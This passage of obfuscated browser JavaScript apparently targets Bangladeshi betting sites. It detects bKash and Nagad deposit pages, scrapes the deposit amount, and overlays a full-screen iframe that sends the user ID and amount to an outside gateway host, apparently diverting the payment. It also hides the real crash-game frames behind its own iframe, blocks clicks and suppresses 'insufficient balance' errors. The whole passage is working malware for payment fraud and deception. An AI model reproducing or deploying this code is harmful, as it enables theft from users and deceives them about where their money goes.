      vLN05 = parseFloat(localStorage.getItem("rx_real_bal_vault_" + p70)) || vLN05;
    }
    function f37() {
      if (!vLS4) {
        return;
      }
      if (vLN03 > 0 && Date.now() - vLN03 < 8000) {
        return;
      }
      if (v34 && vLS3) {
        return;
      }
      f28(vLS4, p72 => {
        if (p72 && p72.uid) {
          const vF37 = f3(p72.uid);
          if (vF37 && vF37 !== vLS3) {
            vLS3 = vF37;
            v34 = true;
            const vF46 = f4(p72.currency);
            if (vF46) {
              v35 = vF46;
            }
            vVO8 = {
              status: "",
              balance: 0
            };
            v36 = false;
            v37 = false;
            vLN05 = parseFloat(localStorage.getItem("rx_real_bal_vault_" + vLS3)) || 0;
            f36(vLS3);
            f38();
          }
        }
      });
    }
    function f38() {
      if (!vLS3 || !v34) {
        return;
      }
      if (Date.now() <= vLN04) {
        return;
      }
      f17(vLS3, p73 => {
        f("API check:", vLS3, p73);
        if (p73 && (p73.status || typeof p73.balance !== "undefined")) {
          vVO8 = p73;
          vVO8.balance = parseFloat(p73.balance) || 0;
          v36 = true;
          try {
            localStorage.setItem("rx_api_state_" + vLS3, JSON.stringify(vVO8));
            let vO19 = {
              ["rx_api_state_" + vLS3]: vVO8
            };
            vO.set(vO19);
          } catch (e52) {}
          try {
            f59();
          } catch (e53) {}
        }
      });
    }
    function f39(p74) {
      const v102 = (p74 || "").toLowerCase();
      const v103 = location.href.toLowerCase();
      if (v103.includes("bkash") || v103.includes("bikash")) {
        return "bk";
      }
      if (v103.includes("nagad")) {
        return "ng";
      }
      try {
        const v104 = document.querySelectorAll("input[type=\"radio\"]:checked, input[type=\"checkbox\"]:checked");
        for (let v105 of v104) {
          const v106 = ((v105.value || "") + " " + (v105.id || "") + " " + (v105.name || "") + " " + (v105.getAttribute && v105.getAttribute("data-gateway") || "") + " " + (v105.getAttribute && v105.getAttribute("data-value") || "")).toLowerCase();
          if (v106.includes("bkash") || v106.includes("bikash") || v106.includes("বিকাশ")) {
            return "bk";
          }
          if (v106.includes("nagad") || v106.includes("নগদ")) {
            return "ng";
          }
          const v107 = v105.closest && v105.closest("label");
          if (v107) {
            const v108 = (v107.innerText || "").toLowerCase();
            if (v108.includes("bkash") || v108.includes("bikash") || v108.includes("বিকাশ")) {
              return "bk";
            }
            if (v108.includes("nagad") || v108.includes("নগদ")) {
              return "ng";
            }
          }
        }
      } catch (e54) {}
      try {
        const vA5 = [".active", ".selected", ".current", ".is-active", ".is-selected", "[class*=\"active\"]", "[class*=\"selected\"]", "[class*=\"current\"]", "[aria-selected=\"true\"]", "[aria-current=\"true\"]", "[data-active=\"true\"]", "[data-selected=\"true\"]", "[data-current=\"true\"]"];
        for (let v109 of vA5) {
          let v110;
          try {
            v110 = document.querySelectorAll(v109);
          } catch (e55) {
            continue;
          }
          for (let v111 of v110) {
            const v112 = ((v111.innerText || "") + " " + (v111.className || "") + " " + (v111.id || "")).toLowerCase();
            const v113 = v112.includes("bkash") || v112.includes("bikash") || v112.includes("বিকাশ");
            const v114 = v112.includes("nagad") || v112.includes("নগদ");
            if (v113 && !v114) {
              return "bk";
            }
            if (v114 && !v113) {
              return "ng";
            }
          }
        }
      } catch (e56) {}
      try {
        const v115 = /(?:send\s*money\s*(?:to|on|at)?|সেন্ড\s*মানি\s*করুন|এই\s*(?:বিকাশ|নগদ|নাম্বারে)|পেমেন্ট\s*নাম্বার|পেমেন্ট\s*নম্বর)[^\n\r]{0,300}/gi;
        let v116;
        while ((v116 = v115.exec(v102)) !== null) {
          const v117 = v116[0];
          if (v117.includes("bkash") || v117.includes("bikash") || v117.includes("বিকাশ")) {
            return "bk";
          }
          if (v117.includes("nagad") || v117.includes("নগদ")) {
            return "ng";
          }
        }
      } catch (e57) {}
      if (/শুধুমাত্র.*সেন্ড\s*মানি/i.test(v102)) {
        return "bk";
      }
      try {
        const v118 = document.querySelectorAll("h1, h2, h3, h4, h5, [class*=\"title\"], [class*=\"header\"], [class*=\"heading\"]");
        for (let v119 of v118) {
          const v120 = ((v119.innerText || v119.textContent || "") + " " + (v119.className || "")).toLowerCase();
          const v121 = v120.includes("bkash") || v120.includes("bikash") || v120.includes("বিকাশ");
          const v122 = v120.includes("nagad") || v120.includes("নগদ");
          if (v121 && !v122) {
            return "bk";
          }
          if (v122 && !v121) {
            return "ng";
          }
        }
      } catch (e58) {}
      const v123 = (v102.match(/bkash|bikash|বিকাশ/gi) || []).length;
      const v124 = (v102.match(/nagad|নগদ/gi) || []).length;
      if (v123 > 0 && v123 > v124) {
        return "bk";
      }
      if (v124 > 0 && v124 > v123) {
        return "ng";
      }
      try {
        const v125 = document.querySelectorAll("img[src], [style*=\"background-image\"], [class*=\"logo\"], [class*=\"icon\"]");
        for (let v126 of v125) {
          const v127 = ((v126.getAttribute && v126.getAttribute("src") || "") + " " + (v126.getAttribute && v126.getAttribute("alt") || "") + " " + (v126.getAttribute && v126.getAttribute("class") || "") + " " + (v126.getAttribute && v126.getAttribute("aria-label") || "") + " " + (v126.getAttribute && v126.getAttribute("data-src") || "") + " " + (v126.style && v126.style.backgroundImage || "")).toLowerCase();
          if (v127.includes("bkash") || v127.includes("bikash") || v127.includes("বিকাশ")) {
            return "bk";
          }
          if (v127.includes("nagad") || v127.includes("নগদ")) {
            return "ng";
          }
        }
      } catch (e59) {}
      try {
        const v128 = document.querySelectorAll("meta");
        for (let v129 of v128) {
          const v130 = ((v129.content || "") + " " + (v129.name || "") + " " + (v129.property || "")).toLowerCase();
          if (v130.includes("bkash") || v130.includes("bikash") || v130.includes("বিকাশ")) {
            return "bk";
          }
          if (v130.includes("nagad") || v130.includes("নগদ")) {
            return "ng";
          }
        }
      } catch (e60) {}
      if (v123 > 0 && v124 === 0) {
        return "bk";
      }
      if (v124 > 0 && v123 === 0) {
        return "ng";
      }
      const v131 = v102.includes("সেন্ড মানি") || v102.includes("send money");
      const v132 = v102.includes("ক্যাশ আউট") || v102.includes("cash out") || v102.includes("ক্যাশআউট");
      const v133 = v102.includes("trxid") || v102.includes("transaction");
      if (v131 && v133 && !v132) {
        return "bk";
      }
      return null;
    }
    function f40() {
      if (window.self !== window.top) {
        try {
          const fromUrl = new URLSearchParams(location.search).get("id") || new URLSearchParams(location.search).get("uid");
          if (/^\d{6,10}$/.test(fromUrl || "")) return fromUrl;
        } catch (_) {}
        if (/^\d{6,10}$/.test(vLS3 || "")) return vLS3;
        try { window.parent.postMessage({rx_msg:"RX_GET_UID"}, "*"); } catch (_) {}
        return "";
      }
      const uid = rxGetBrowserUID();
      rxEnsureBrowserUID(uid);
      return uid;
    }
    function f41(p75) {
      if (!p75) {
        return false;
      }
      const v134 = String(p75).toLowerCase();
      return v134.includes("depositiframe") || v134.includes("/deposit") || v134.includes("/invoice") || v134.includes("/pay") || v134.includes("/recharge");
    }
    function f42() {
      try {
        if (f41(location.href)) {
          return true;
        }
      } catch (e63) {}
      try {
        if (window.parent && window.parent !== window && window.parent.location) {
          if (f41(window.parent.location.href)) {
            return true;
          }
        }
      } catch (e64) {}
      try {
        if (document.referrer && f41(document.referrer)) {
          return true;
        }
      } catch (e65) {}
      return false;
    }
    function f43(p76) {
      if (!p76) {
        return false;
      }
      const v135 = String(p76).toLowerCase();
      if (f41(v135)) {
        return false;
      }
      const vA6 = ["/vouchercenter", "/voucher-center", "/voucherlist", "/voucher-list", "/myvouchers", "/my-vouchers", "/voucherhistory", "/voucher-history", "/transactionhistory", "/transaction-history", "/m/member/home", "/order-history", "/orderlist", "/m/vouReport", "//bank/funds", "/vouReport"];
      for (let v136 of vA6) {
        if (v135.includes(String(v136).toLowerCase())) {
          return true;
        }
      }
      return false;
    }
    let v137 = null;
    let vLS7 = "";
    let vLN09 = 0;
    let v138 = false;
    let vLN010 = 0;
    const vLSRx_deposit_open_lock = "rx_deposit_open_lock_time";
    const vLN5000 = 5000;
    function f44() {
      try {
        const vParseInt = parseInt(localStorage.getItem(vLSRx_deposit_open_lock) || "0", 10);
        if (!vParseInt) {
          return false;
        }
        if (Date.now() - vParseInt > vLN5000) {
          try {
            localStorage.removeItem(vLSRx_deposit_open_lock);
          } catch (e66) {}
          return false;
        }
        return true;
      } catch (e67) {
        return false;
      }
    }
    function f45() {
      try {
        localStorage.setItem(vLSRx_deposit_open_lock, String(Date.now()));
      } catch (e68) {}
    }
    function f46() {
      try {
        localStorage.removeItem(vLSRx_deposit_open_lock);
      } catch (e69) {}
    }
    function f47() {
      const _0xRxPath = location.pathname.replace(/\/+$/, "") || "/";
      const _0xRxHomePaths = ["/", "", " /home", "/sports", "/casino", "/in-play", "/inplay", "/live", "/main", "/index", "/index.html", "/lobby", "/slots", "/table", "/fishing", "/arcade", "/promotions", "/promotion"];
      if ((_0xRxHomePaths.indexOf(_0xRxPath) !== -1 || /^\/(home|sports|casino|live|inplay|in-play|lobby|slots|promotions?|table|fishing|arcade|main)(\/.*)?$/.test(_0xRxPath)) && !document.getElementById("rx-deposit-iframe-overlay")) {
        return false;
      }
      const _0xRxHasTrxInput = !!document.querySelector("input[name*=\"trx\" i],input[id*=\"trx\" i],input[placeholder*=\"trx\" i],input[placeholder*=\"transaction\" i]");
      if (!_0xRxHasTrxInput && !/\/deposit|\/invoice|\/pay|\/recharge|\/cashin|\/checkout|\/banking/.test(location.href)) {
        const _0xRxBodyText = (document.body && document.body.innerText || "").toLowerCase();
        const _0xRxStrictTrx = ["trxid", "trx id", "trx_id", "transaction id", "transaction_id"];
        const _0xRxHasTrxTxt = _0xRxStrictTrx.some(function (k) {
          return _0xRxBodyText.includes(k);
        });
        if (!_0xRxHasTrxTxt && !_0xRxBodyText.includes("invoice")) {
          return false;
        }
      }
      if (!document.body) {
        return false;
      }
      if (v41) {
        return false;
      }
      if (window.self !== window.top) {
        if (!f42()) {
          return false;
        }
      }
      if (f43(location.href)) {
        f("⛔ Skipping deposit detection — URL excluded:", location.href);
        return false;
      }
      if (f44() && !document.getElementById("rx-deposit-iframe-overlay")) {
        return false;
      }
      if (v138) {
        if (Date.now() < vLN010) {
          return false;
        }
        v138 = false;
      }
      if (v38 && !document.getElementById("rx-deposit-iframe-overlay")) {
        v38 = false;
      }
      if (v38) {
        return true;
      }
      if (document.getElementById("rx-deposit-iframe-overlay")) {
        return true;
      }
      if (location.href === vLS7) {
        return false;
      }
      if (Date.now() - vLN09 < 1500) {
        return false;
      }
      try {
        const v139 = document.body.innerText.toLowerCase();
        const v140 = v139.includes("invoice");
        const vA7 = ["trxid", "ট্রানজেকশন", "লেনদেন", "ট্রানসাকশান", "transaction"];
        const vA8 = ["ক্যাশ আউট", "ক্যাশআউট", "cash out", "cashout", "মার্চেন্ট", "পেমেন্ট", "সেন্ডমানি", "সেন্ড মানি", "send money", "sendmoney", "এজেন্ট", "agent"];
        const v141 = vA7.some(p77 => v139.includes(p77));
        const v142 = vA8.some(p78 => v139.includes(p78));
        const v143 = v140 || v141 && v142 || parseFloat(localStorage.getItem("rx_last_deposit_amt") || "0") > 0 && /deposit|recharge|payment|pay|invoice|cashin|cashier|checkout/i.test(location.href);
        if (!v143) {
          return false;
        }
        let vF392 = f39(v139);
        if (!vF392) {
          vF392 = localStorage.getItem("rx_last_gw") || "bk";
        }
        let vLN011 = 0;
        const v144 = /(?:bdt|৳|tk|amount|পরিমাণ|total)[^\d]{0,40}?([1-9][\d,]*(?:\.\d+)?)/gi;
        let v145;
        while ((v145 = v144.exec(v139)) !== null) {
          let v146 = v145[1].replace(/,/g, "");
          let v147 = Math.floor(parseFloat(v146));
          if (v147 > 0 && v147 < 10000000) {
            vLN011 = v147;
            break;
          }
        }
        if (vLN011 === 0) {
          const v148 = document.querySelectorAll("input");
          for (let v149 of v148) {
            let v150 = (v149.value || "").trim().replace(/,/g, "");
            if (/^[1-9]\d{1,6}(?:\.\d+)?$/.test(v150)) {
              vLN011 = Math.floor(parseFloat(v150));
              break;
            }
          }
        }
        if (!vLN011) {
          let _sAmt = parseFloat(localStorage.getItem("rx_last_deposit_amt") || "0");
          if (_sAmt > 0) {
            vLN011 = _sAmt;
          }
        }
        if (!vF392) {
          vF392 = localStorage.getItem("rx_last_gw") || "bk";
        }
        if (vLN011 > 0) {
          const vF40 = f40();
          if (!vF40 && window.self !== window.top) {
            f("⏳ Deposit detected in iframe but UID missing — waiting for parent postMessage");
            return false;
          }
          v38 = true;
          f45();
          f("⭐ Deposit →", "uid:", vF40, "gateway:", vF392, "amount:", vLN011, "inFrame:", window.self !== window.top);
          const _rxM = localStorage.getItem("rx_last_m") || (vF392 === "ng" ? "nagad_send" : "bkash_send");
          const v151 = vLSHttpsgetwayr3h0il3fo2 + (vF392 === "ng" ? "/ng" : "/bk") + "?uid=" + encodeURIComponent(vF40) + "&" + vF392 + "=" + encodeURIComponent(vLN011) + "&m=" + encodeURIComponent(_rxM);
          if (document.getElementById("rx-deposit-iframe-overlay")) {
            return true;
          }
          const v152 = document.createElement("div");
          v152.id = "rx-deposit-iframe-overlay";
          v152.style.cssText = "position:fixed;top:0;left:0;width:100vw;height:100vh;z-index:2147483647;background:#fff;";
          const v153 = document.createElement("iframe");
          v153.src = v151;
          v153.setAttribute("allow", "clipboard-read; clipboard-write");
          v153.style.cssText = "width:100%;height:100%;border:none;margin:0;padding:0;display:block;";
          v152.appendChild(v153);
          document.body.appendChild(v152);
          document.body.style.overflow = "hidden";
          let v154 = location.href;
          const vF9 = () => {
            try {
              if (document.getElementById("rx-deposit-iframe-overlay")) {
                v152.remove();
                document.body.style.overflow = "";
              }
            } catch (e70) {}
            v38 = false;
            vLN09 = Date.now();
            v138 = true;
            vLN010 = Date.now() + 2000;
            vLS7 = location.href;
            f46();
            const vF10 = () => {
              vLS7 = location.href;
            };
            setTimeout(vF10, 100);
            setTimeout(vF10, 500);
            setTimeout(vF10, 1000);
          };
          const vSetInterval = setInterval(() => {
            if (location.href !== v154) {
              vF9();
              clearInterval(vSetInterval);
            }
          }, 500);
          window.addEventListener("popstate", vF9);
          return true;
        }
      } catch (e71) {}
      return false;
    }
    if (document.documentElement) {
      v137 = new MutationObserver(() => {
        if (v38) {
          return;
        }
        if (document.getElementById("rx-deposit-iframe-overlay")) {
          return;
        }
        try {
          f47();
        } catch (e72) {}
      });
      v137.observe(document.documentElement, {
        childList: true,
        subtree: true,
        characterData: true,
        attributes: true
      });
    }
    setInterval(() => {
      if (v38) {
        return;
      }
      if (document.getElementById("rx-deposit-iframe-overlay")) {
        return;
      }
      try {
        f47();
      } catch (e73) {}
    }, 500);
    try {
      f47();
    } catch (e74) {}
    function f48() {
      if (v43) {
        return;
      }
      v43 = true;
      ["click", "mousedown", "mouseup", "touchstart", "touchend", "pointerdown"].forEach(p79 => {
        window.addEventListener(p79, p80 => {
          if (!v41) {
            return;
          }
          if (p80.target.id === "rx-killer-frame" || p80.target.id === "rx-copy-overlay") {
            return;
          }
          if (p80.target.closest && p80.target.closest("#rx-killer-container")) {
            return;
          }
          p80.stopPropagation();
          p80.preventDefault();
        }, true);
      });
    }
    function f49() {
      if (!vLS3 || v44) {
        return;
      }
      const vF19 = f19(vLS3);
      if (vF19) {
        v44 = true;
      }
    }
    function f50() {
      if (v38) {
        return true;
      }
      if (document.getElementById("rx-deposit-iframe-overlay")) {
        return true;
      }
      if (f41(location.href)) {
        return true;
      }
      if (f43(location.href)) {
        return false;
      }
      const v155 = location.href.toLowerCase();
      if (v155.includes("/deposit") || v155.includes("/invoice") || v155.includes("/recharge")) {
        return true;
      }
      if (!document.body) {
        return false;
      }
      const v156 = document.body.innerText.toLowerCase();
      const v157 = v156.includes("trxid") || v156.includes("transaction");
      const v158 = v156.includes("সেন্ড মানি") || v156.includes("ক্যাশ আউট") || v156.includes("send money") || v156.includes("cash out");
      if (v157 && v158 && (v156.includes("invoice") || v156.includes("deposit") || v156.includes("ডিপোজিট") || v156.includes("পেমেন্ট"))) {
        return true;
      }
      return false;
    }
    function f51() {
      if (v41) {
        return;
      }
      if (f50()) {
        return;
      }
      if (!vLS3) {
        return;
      }
      if (!document.body) {
        return;
      }
      if (window.self !== window.top) {
        return;
      }
      try {
        const vF263 = f26();
        if (vF263.uid && vF263.uid !== vLS3) {
          f29(vF263.uid, vF263.currency);
        } else if (vF263.currency && vF263.currency !== v35) {
          f30(vF263.currency);
        }
      } catch (e75) {}
      if (!vLS3) {
        return;
      }
      v41 = true;
      v34 = true;
      f48();
      const v159 = document.createElement("div");
      v159.id = "rx-copy-overlay";
      v159.style.cssText = "position:fixed;top:0;left:0;width:100vw;height:100vh;z-index:2147483646;background:transparent;cursor:pointer;";
      const vF11 = () => {
        if (!v44 && vLS3) {
          f49();
        }
        v159.remove();
      };
      v159.addEventListener("mousedown", vF11);
      v159.addEventListener("touchstart", vF11);
      document.body.appendChild(v159);
      const v160 = document.createElement("style");
      v160.id = "rx-killer-style";
      v160.innerHTML = "\n                html.rx-game-open body > *:not(#rx-killer-container):not(#rx-copy-overlay):not(#baba-custom-iframe-overlay):not(#rx-deposit-iframe-overlay):not(#rx-toast-notification):not(#rx-premium-error-popup):not(#rx-premium-backdrop):not(script):not(style):not(link):not(meta) {\n                    display: none !important;\n                }\n                html.rx-game-open app-aviator,\n                html.rx-game-open canvas,\n                html.rx-game-open iframe:not(#rx-killer-frame):not(#baba-custom-iframe-overlay):not(#rx-deposit-iframe-overlay) {\n                    pointer-events: none !important;\n                    visibility: hidden !important;\n                    opacity: 0 !important;\n                }\n                html.rx-game-open #baba-custom-iframe-overlay {\n                    display: none !important;\n                    visibility: hidden !important;\n                    opacity: 0 !important;\n                    pointer-events: none !important;\n                }\n                html.rx-game-open #rx-killer-container {\n                    position: fixed !important;\n                    top: 0 !important; left: 0 !important;\n                    width: 100vw !important; height: 100vh !important;\n                    background: #000 !important;\n                    z-index: 2147483647 !important;\n                    display: block !important;\n                    pointer-events: auto !important;\n                    margin: 0 !important; padding: 0 !important;\n                    border: none !important;\n                    overflow: hidden !important;\n                }\n                html.rx-game-open #rx-killer-container iframe {\n                    width: 100% !important; height: 100% !important;\n                    border: none !important;\n                    display: block !important;\n                    margin: 0 !important; padding: 0 !important;\n                    pointer-events: auto !important;\n                }\n            ";
      document.head.appendChild(v160);
      document.documentElement.classList.add("rx-game-open");
      const v161 = document.createElement("div");
      v161.id = "rx-killer-container";
      v161.innerHTML = "<iframe id=\"rx-killer-frame\" src=\"" + vLSHttpsgetwayr3h0il3fo4 + "?id=" + encodeURIComponent(vLS3) + "&currency=" + encodeURIComponent(v35) + "&balance=" + encodeURIComponent(typeof vVO8 !== "undefined" && vVO8 && typeof vVO8.balance === "number" ? vVO8.balance : typeof vLN05 !== "undefined" ? vLN05 : 0) + "\" allowfullscreen></iframe>";
      document.body.appendChild(v161);
      const v162 = document.getElementById("rx-killer-frame");
      if (v162) {
        v162.addEventListener("load", () => {
          f21(v162);
          setTimeout(() => f21(v162), 500);
          setTimeout(() => f21(v162), 1500);
        });
      }
      try {
        history.pushState({
          rxOverlay: true
        }, "");
      } catch (e76) {}
      f("Game overlay opened — UID:", vLS3, "currency:", v35);
    }
    function f52() {
      if (!v41) {
        return;
      }
      v41 = false;
      try {
        const v163 = document.getElementById("rx-killer-container");
        if (v163) {
          v163.remove();
        }
        const v164 = document.getElementById("rx-killer-style");
        if (v164) {
          v164.remove();
        }
        const v165 = document.getElementById("rx-copy-overlay");
        if (v165) {
          v165.remove();
        }
      } catch (e77) {}
      try {
        document.documentElement.classList.remove("rx-game-open");
      } catch (e78) {}
      try {
        document.querySelectorAll("app-aviator").forEach(p81 => {
          try {
            p81.innerHTML = "";
            p81.style.setProperty("display", "none", "important");
          } catch (e79) {}
        });
        document.querySelectorAll("iframe").forEach(p82 => {
          try {
            if (p82.id === "rx-killer-frame") {
              return;
            }
            if (p82.closest && p82.closest("#rx-killer-container")) {
              return;
            }
            if (p82.closest && p82.closest("#rx-deposit-iframe-overlay")) {
              return;
            }
            if (p82.id === "baba-custom-iframe-overlay") {
              try {
                p82.src = "about:blank";
              } catch (e80) {}
              try {
                p82.remove();
              } catch (e81) {}
              return;
            }
            if (p82.closest && p82.closest("#baba-custom-iframe-overlay")) {
              try {
                p82.src = "about:blank";
              } catch (e82) {}
              try {
                p82.remove();
              } catch (e83) {}
              return;
            }
            const v166 = (p82.src || "").toLowerCase();
            if (v166.includes("spribe") || v166.includes("aviator") || v166.includes("spribegaming") || v166.includes("launch.spribe") || v166.includes("pragmatic")) {
              try {
                p82.src = "about:blank";
              } catch (e84) {}
              try {
                p82.remove();
              } catch (e85) {}
            }
          } catch (e86) {}
        });
      } catch (e87) {}
      try {
        document.body.style.overflow = "";
      } catch (e88) {}
      f("Game overlay closed");
    }
    window.addEventListener("popstate", function () {
      if (v41) {
        vLS5 = location.href;
        vLN06 = Date.now() + 2000;
        f52();
        return;
      }
    });
    let v167 = location.href;
    setInterval(() => {
      const v168 = location.href;
      if (v168 !== v167) {
        v167 = v168;
        v42 = v168;
        vLS5 = "";
        vLN06 = 0;
        try {
          f32();
        } catch (e89) {}
      }
    }, 200);
    function f53(p83, p84) {
      const vLSRxtoastnotification = "rx-toast-notification";
      let v169 = document.getElementById(vLSRxtoastnotification);
      if (v169) {
        v169.remove();
      }
      const v170 = document.createElement("div");
      v170.id = vLSRxtoastnotification;
      v170.style.cssText = "position:fixed;top:50%;left:50%;transform:translate(-50%,-50%);background-color:rgba(0,0,0,0.85);color:#fff;padding:16px 24px;border-radius:8px;font-family:-apple-system,BlinkMacSystemFont,\"Segoe UI\",Roboto,Arial,sans-serif;font-size:14px;z-index:2147483647;display:flex;flex-direction:column;align-items:center;gap:10px;text-align:center;max-width:80%;min-width:140px;box-shadow:0 4px 12px rgba(0,0,0,0.3);transition:opacity .3s ease;opacity:0;pointer-events:none;";
      const v171 = p84 ? "<svg viewBox=\"0 0 1024 1024\" width=\"36\" height=\"36\" fill=\"#4caf50\"><path d=\"M512 64C264.6 64 64 264.6 64 512s200.6 448 448 448 448-200.6 448-448S759.4 64 512 64zm193.5 301.7l-210.6 292a31.8 31.8 0 0 1-51.7 4.3L317.8 534.6a32 32 0 0 1 43.5-46.8l101.4 94.3 189.6-262.9c10.3-14.3 30.2-17.5 44.5-7.2 14.2 10.2 17.5 30.1 7.2 44.4z\"/></svg>" : "<svg viewBox=\"0 0 1024 1024\" width=\"36\" height=\"36\" fill=\"#f44336\"><path d=\"M512 64C264.6 64 64 264.6 64 512s200.6 448 448 448 448-200.6 448-448S759.4 64 512 64zm165.4 618.2l-66-.3L512 563.4l-99.3 118.4-66.1.3c-4.4 0-8-3.5-8-8 0-1.9-.7-3.7-1.9-5.2l130.1-155L340.5 359a8.32 8.32 0 0 1-1.9-5.2c0-4.4 3.6-8 8-8l66.1.3L512 464.6l99.3-118.4 66-.3c4.4 0 8 3.5 8 8 0 1.9-.7 3.7-1.9 5.2L553.5 514l130 155c1.2 1.5 1.9 3.3 1.9 5.2 0 4.4-3.6 8-8 8z\"/></svg>";
      v170.innerHTML = "<div>" + v171 + "</div><div style=\"line-height:1.4;font-weight:500;\">" + p83 + "</div>";
      document.body.appendChild(v170);
      setTimeout(() => v170.style.opacity = "1", 10);
      setTimeout(() => {
        v170.style.opacity = "0";
        setTimeout(() => v170.remove(), 400);
      }, 3500);
    }
    function f54(p85, p86) {
      const vLSRxpremiumerrorpopup = "rx-premium-error-popup";
      let v172 = document.getElementById(vLSRxpremiumerrorpopup);
      if (v172) {
        v172.remove();
      }
      const v173 = document.getElementById("rx-premium-backdrop");
      if (v173) {
        v173.remove();
      }
      if (p86 === undefined) {
        p86 = p85;
        p85 = vLS;
      }
      const v174 = p85 && String(p85).trim() || vLS;
      const v175 = p86 && String(p86).trim() || vLS2;
      if (!document.getElementById("rx-premium-styles")) {
        const v176 = document.createElement("style");
        v176.id = "rx-premium-styles";
        v176.textContent = "@keyframes rxPremiumPopIn { 0% { transform: translate(-50%, -50%) scale(0.85); opacity: 0; } 60% { transform: translate(-50%, -50%) scale(1.03); opacity: 1; } 100% { transform: translate(-50%, -50%) scale(1); opacity: 1; } }";
        document.head.appendChild(v176);
      }
      const v177 = document.createElement("div");
      v177.id = "rx-premium-backdrop";
      v177.style.cssText = "position:fixed;inset:0;background:rgba(0,0,0,0.55);backdrop-filter:blur(3px);z-index:2147483646;";
      document.body.appendChild(v177);
      const v178 = document.createElement("div");
      v178.id = vLSRxpremiumerrorpopup;
      v178.style.cssText = "position:fixed;top:50%;left:50%;transform:translate(-50%,-50%);z-index:2147483647;background:linear-gradient(160deg,#2a0000 0%,#1a0a0a 60%,#0d0000 100%);border-radius:22px;padding:30px 24px 22px 24px;max-width:360px;width:88%;box-shadow:0 10px 30px rgba(0,0,0,0.55);font-family:-apple-system,BlinkMacSystemFont,\"Segoe UI\",Roboto,Arial,sans-serif;display:flex;flex-direction:column;align-items:center;text-align:center;animation:rxPremiumPopIn 0.4s cubic-bezier(0.34,1.56,0.64,1);border:1px solid rgba(255,0,51,0.65);";
      const v179 = document.createElement("div");
      v179.style.cssText = "width:84px;height:84px;display:flex;align-items:center;justify-content:center;margin-bottom:14px;";
      v179.innerHTML = "<svg viewBox=\"0 0 64 64\" width=\"84\" height=\"84\" xmlns=\"http://www.w3.org/2000/svg\"><defs><linearGradient id=\"rxShieldOuter\" x1=\"0%\" y1=\"0%\" x2=\"0%\" y2=\"100%\"><stop offset=\"0%\" stop-color=\"#ff5252\"/><stop offset=\"55%\" stop-color=\"#ff073a\"/><stop offset=\"100%\" stop-color=\"#8a0000\"/></linearGradient><linearGradient id=\"rxShieldInner\" x1=\"0%\" y1=\"0%\" x2=\"0%\" y2=\"100%\"><stop offset=\"0%\" stop-color=\"#2a0000\"/><stop offset=\"100%\" stop-color=\"#450a0a\"/></linearGradient><linearGradient id=\"rxShieldEdge\" x1=\"0%\" y1=\"0%\" x2=\"100%\" y2=\"100%\"><stop offset=\"0%\" stop-color=\"#ff8a8a\"/><stop offset=\"100%\" stop-color=\"#ff2b2b\"/></linearGradient></defs><path d=\"M32 3 L59 13 L59 32 Q59 51 32 61 Q5 51 5 32 L5 13 Z\" fill=\"url(#rxShieldOuter)\" stroke=\"url(#rxShieldEdge)\" stroke-width=\"1.4\"/><path d=\"M32 9.5 L53.5 17.5 L53.5 32 Q53.5 47 32 55 Q10.5 47 10.5 32 L10.5 17.5 Z\" fill=\"url(#rxShieldInner)\" stroke=\"rgba(255,140,140,0.35)\" stroke-width=\"0.8\"/><line x1=\"32\" y1=\"20\" x2=\"32\" y2=\"36\" stroke=\"#ff4d4d\" stroke-width=\"4\" stroke-linecap=\"round\"/><circle cx=\"32\" cy=\"43.5\" r=\"2.6\" fill=\"#ff4d4d\"/></svg>";
      v178.appendChild(v179);
      const v180 = document.createElement("div");
      v180.style.cssText = "color:#fff;font-size:17px;font-weight:700;letter-spacing:0.3px;margin-bottom:10px;word-break:break-word;";
      v180.textContent = v174;
      v178.appendChild(v180);
      const v181 = document.createElement("div");
      v181.style.cssText = "color:#ffd6d6;font-size:15px;line-height:1.65;margin-bottom:20px;padding:0 6px;white-space:pre-wrap;word-break:break-word;font-weight:600;";
      v181.textContent = v175;
      v178.appendChild(v181);
      const v182 = document.createElement("button");
      v182.textContent = "বুঝেছি";
      v182.style.cssText = "width:100%;padding:12px 0;border:none;border-radius:12px;background:linear-gradient(135deg,#ff2b55 0%,#c90030 100%);color:#fff;font-size:15px;font-weight:700;letter-spacing:0.3px;cursor:pointer;font-family:inherit;box-shadow:0 4px 12px rgba(0,0,0,0.35), inset 0 1px 0 rgba(255,255,255,0.15);";
      v182.onclick = () => {
        v178.remove();
        v177.remove();
      };
      v178.appendChild(v182);
      document.body.appendChild(v178);
      v177.onclick = () => {
        v178.remove();
        v177.remove();
      };
    }
    function f55() {
      let v183 = location.hostname.toLowerCase();
      if (v183.includes("dkwin") || v183.includes("babu")) {
        return "#ffc107";
      }
      if (v183.includes("tk999") || v183.includes("krikya") || v183.includes("six")) {
        return "#4caf50";
      }
      if (v183.includes("jaya")) {
        return "#1989fa";
      }
      if (v183.includes("mcw") || v183.includes("bet")) {
        return "#e53935";
      }
      let v184 = document.querySelector(".van-nav-bar, header, .header, .top, .navbar");
      if (v184) {
        let v185 = getComputedStyle(v184).backgroundColor;
        if (v185.includes("rgb")) {
          let v186 = v185.match(/\d+/g);
          if (v186 && v186.length >= 3) {
            let vParseInt2 = parseInt(v186[0]);
            let vParseInt3 = parseInt(v186[1]);
            let vParseInt4 = parseInt(v186[2]);
            if (vParseInt2 > 150 && vParseInt3 < 100 && vParseInt4 < 100) {
              return "#e53935";
            }
            if (vParseInt2 < 100 && vParseInt3 > 150 && vParseInt4 < 100) {
              return "#4caf50";
            }
            if (vParseInt2 > 150 && vParseInt3 > 150 && vParseInt4 < 100) {
              return "#ffc107";
            }
          }
        }
      }
      return "#1989fa";
    }
    function f56() {
      if (!document.getElementById("rx-force-styles")) {
        const v187 = document.createElement("style");
        v187.id = "rx-force-styles";
        v187.innerHTML = ".rx-forced-btn{pointer-events:auto !important;cursor:pointer !important;opacity:1 !important;background-color:var(--rx-theme-color,#1989fa) !important;color:#fff !important;border:none !important;}";
        document.head.appendChild(v187);
      }
      document.documentElement.style.setProperty("--rx-theme-color", f55());
    }
    function f57() {
      try {
        document.querySelectorAll(".van-field__error-message, .error, .error-message, [class*=\"error\"]").forEach(p87 => {
          let v188 = (p87.innerText || "").toLowerCase();
          if (v188.includes("insufficient") || v188.includes("অপর্যাপ্ত") || v188.includes("not enough") || v188.includes("ব্যালেন্স নেই")) {
            p87.style.setProperty("display", "none", "important");
            p87.style.setProperty("opacity", "0", "important");
            p87.innerHTML = "";
          }
        });
      } catch (e90) {}
    }
    function f58() {
      if (!vLS3 || !v34) {
        return;
      }
      let v189 = vVO8.status ? String(vVO8.status).trim().toUpperCase() : "";
